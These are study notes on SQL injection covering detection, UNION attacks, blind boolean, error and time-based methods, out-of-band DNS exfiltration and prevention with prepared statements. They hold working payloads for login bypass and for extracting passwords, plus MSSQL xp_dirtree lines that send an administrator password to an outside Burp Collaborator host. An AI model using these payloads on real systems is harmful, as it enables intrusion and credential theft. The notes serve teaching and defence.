# SQL Injection (SQLi) — Study Notes

**SQL Injection (SQLi)** occurs when an attacker interferes with database queries made by an application.
* **Impact:** Unauthorized data retrieval (other users' data or accessible DB data), data modification/deletion, Denial of Service (DoS), or compromise of the underlying server and back-end infrastructure.
* **Common Injection Locations:** `WHERE` clauses in `SELECT` (most common), `UPDATE` values or `WHERE` clauses, `INSERT` values, `SELECT` table or column names, and `ORDER BY` clauses.

---

## 1. Detection Methodology
Test every input entry point systematically (or use **Burp Scanner** for fast, reliable coverage):

| Test Type | Example Payload / Action | What to Look For |
| :--- | :--- | :--- |
| **Single Quote Probing** | `'` | Database error messages or response anomalies. |
| **Logic Evaluation** | SQL syntax evaluating to original vs. different value | Systematic differences in application responses. |
| **Boolean Conditions** | `OR 1=1` vs. `OR 1=2` | Differences in returned application responses. |
| **Time Delays** | DB-specific delay/sleep payloads | Differences in HTTP response time. |
| **Out-of-Band (OAST)** | Payloads triggering out-of-band network interactions | External interactions observed via **Burp Collaborator**. |

---

## 2. In-Band Exploitation (Visible Results)

### Retrieving Hidden Data & Bypassing Logic
* **Bypassing filters:** `https://insecure-website.com/products?category=Gifts'--` turns `SELECT * FROM products WHERE category = 'Gifts' AND released = 1` into `... WHERE category = 'Gifts'--' AND released = 1`, commenting out `AND released = 1` and returning unreleased items.
* **Returning all rows/categories:** `https://insecure-website.com/products?category=Gifts'+OR+1=1--` makes the condition always true (`1=1`), returning all products across categories.
  > **Warning:** Be careful injecting `OR 1=1`—applications often reuse request parameters across multiple queries, and hitting an `UPDATE` or `DELETE` statement can cause accidental data loss.
* **Authentication bypass:** Submitting `administrator'--` as the username with a blank password comments out the password check (`WHERE username = 'administrator'--' AND password = ''`), logging in as `administrator`.

### UNION Attacks
Appends results from an injected `SELECT` query to the original query (`SELECT a, b FROM table1 UNION SELECT c, d FROM table2`) when query results appear in the response.

**Two strict requirements:**
1. Individual queries must return the **same number of columns**.
2. Data types in each column must be **compatible** across queries.

#### Step-by-Step UNION Workflow
1. **Determine Column Count (2 methods):**
   * **`ORDER BY` method:** Increment `' ORDER BY 1--`, `' ORDER BY 2--`, `' ORDER BY 3--`, etc., until an out-of-range error, generic error, or result difference indicates the limit was exceeded.
   * **`UNION SELECT NULL` method:** Probe with `' UNION SELECT NULL--`, `' UNION SELECT NULL,NULL--`, etc. `NULL` is convertible to common data types, maximizing compatibility when the column count matches (though response behavior varies by app code).
2. **Find Columns Compatible with String Data:**
   * Place a string test value like `'a'` into each column in turn (`' UNION SELECT 'a',NULL,NULL,NULL--`, `' UNION SELECT NULL,'a',NULL,NULL--`, etc.). A type-conversion error (such as converting `'a'` to `int`) indicates an incompatible column; a visible `'a'` without error indicates a string-compatible column.
3. **Retrieve Target Data:**
   * Extract columns directly: `' UNION SELECT username, password FROM users--`
   * **Single-column output:** Concatenate fields with a separator—for example on Oracle using `||`:
     `' UNION SELECT username || '~' || password FROM users--` (returning values like `administrator~s3cure`).

### Database Fingerprinting & Enumeration

| Database Type | Version Query | Comment Syntax | Key Notes |
| :--- | :--- | :--- | :--- |
| **Microsoft SQL Server** | `SELECT @@version` | `--` | Uses `information_schema` |
| **MySQL** | `SELECT @@version` | `-- ` (requires trailing space) or `#` | Uses `information_schema` |
| **PostgreSQL** | `SELECT version()` | `--` | Uses `information_schema` |
| **Oracle** | `SELECT * FROM v$version` | `--` | Every `SELECT` requires `FROM` (use `FROM DUAL`, e.g., `' UNION SELECT NULL FROM DUAL--`); no `information_schema` |

* **Listing Tables & Columns (non-Oracle):**
  * Tables: `SELECT * FROM information_schema.tables`
  * Columns: `SELECT * FROM information_schema.columns WHERE table_name = 'Users'`

---

## 3. Blind SQL Injection
Occurs when SQLi exists, but HTTP responses do not include query results or database error details, making standard `UNION` attacks ineffective.

### 1. Conditional Responses (Boolean-Based)
* **How it works:** Exploits observable response differences when a query returns data vs. doesn't (e.g., `"Welcome back"` on a valid `TrackingId` cookie).
* **Boolean check:** Compare `xyz' AND '1'='1` (true $\rightarrow$ `"Welcome back"`) against `xyz' AND '1'='2` (false $\rightarrow$ no `"Welcome back"`).
* **Extracting data one character at a time:**
  ```sql
  xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
  xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
  xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
  ```
  *(Note: Use `SUBSTR` instead of `SUBSTRING` on databases that require it).*

### 2. Error-Based SQLi
* **Conditional Errors:** When boolean response changes don't appear, trigger a database error only when a condition is true so an unhandled error alters the HTTP response:
  ```sql
  xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
  xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
  ```
  Character extraction example:
  ```sql
  xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
  ```
* **Verbose Error Extraction:** Verbose error messages can reveal query structure (such as an unterminated string literal showing the SQL query) or leak data directly by forcing an incompatible type conversion (such as `CAST(... AS int)`):
  ```sql
  CAST((SELECT example_column FROM example_table) AS int)
  -- e.g., ERROR: invalid input syntax for type integer: "Example data"
  ```
  Helpful when character limits restrict conditional responses.

### 3. Time-Based Blind SQLi
* **How it works:** When errors are caught and handled gracefully without response differences, inject payloads that delay synchronous query execution only when a condition is true, measuring HTTP response delay.
* **MSSQL Example:**
  ```sql
  '; IF (1=2) WAITFOR DELAY '0:0:10'--
  '; IF (1=1) WAITFOR DELAY '0:0:10'--
  ```
  Character extraction example:
  ```sql
  '; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
  ```

### 4. Out-of-Band (OAST) Techniques
* **How it works:** When queries execute asynchronously (no response differences, errors, or delays), trigger out-of-band network interactions—most reliably **DNS** (as DNS egress is commonly allowed)—to a controlled server such as **Burp Collaborator**. Often preferred even when other blind methods work due to high reliability and direct exfiltration.
* **Triggering a DNS Lookup (MSSQL):**
  ```sql
  '; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
  ```
* **Exfiltrating Data via DNS (MSSQL):**
  ```sql
  '; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--
  ```
  *(Captures data in the DNS query subdomain, e.g., `S3cure.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net`).*

---

## 4. Contexts, Attack Orders & Prevention

### Different Contexts & Filter/WAF Evasion
* SQLi can occur in **any** controllable input processed in a SQL query, including **JSON**, **XML**, cookies, or other data formats.
* Structured formats may allow encoding or escaping tricks to bypass naive keyword filters/WAFs—for example, using XML character reference `&#x53;` for `S` in `SELECT`:
  ```xml
  <stockCheck>
      <productId>123</productId>
      <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>
  </stockCheck>
  ```
  *(Decoded server-side before reaching the SQL interpreter).*

### First-Order vs. Second-Order SQLi
* **First-Order SQLi:** User input from an HTTP request is incorporated unsafely into a SQL query immediately during that request.
* **Second-Order (Stored) SQLi:** Input is stored safely in the database first (no injection at storage time), then later retrieved in another request and concatenated unsafely into a SQL query because the developer mistakenly treats stored DB data as trusted.

### Prevention: Parameterized Queries (Prepared Statements) & Limits
Use **parameterized queries** (prepared statements) so input is bound as data rather than concatenated into SQL code:

```java
// Vulnerable (string concatenation)
String query = "SELECT * FROM products WHERE category = '" + input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);

// Safe (parameterized query)
PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```

#### Where Prepared Statements Work vs. Where They Don't

| Query Part | Parameterized Query Supported? | Alternative / Required Approach |
| :--- | :--- | :--- |
| **Data values** (`WHERE` values, `INSERT` values, `UPDATE` values) | **Yes** | Use parameterized queries with placeholders. |
| **Table or column names** | **No** | Use strict allow-lists of permitted values or different application logic. |
| **`ORDER BY` clause** | **No** | Use strict allow-lists of permitted values or different application logic. |

* **Hard-coded query strings only:** The SQL query string passed to prepare must always be a hard-coded constant—never include variable data from any source.
* **No "trusted data" exceptions:** Do not make case-by-case exceptions using string concatenation for data assumed to be safe; origins can be misjudged or upstream changes can introduce tainted data.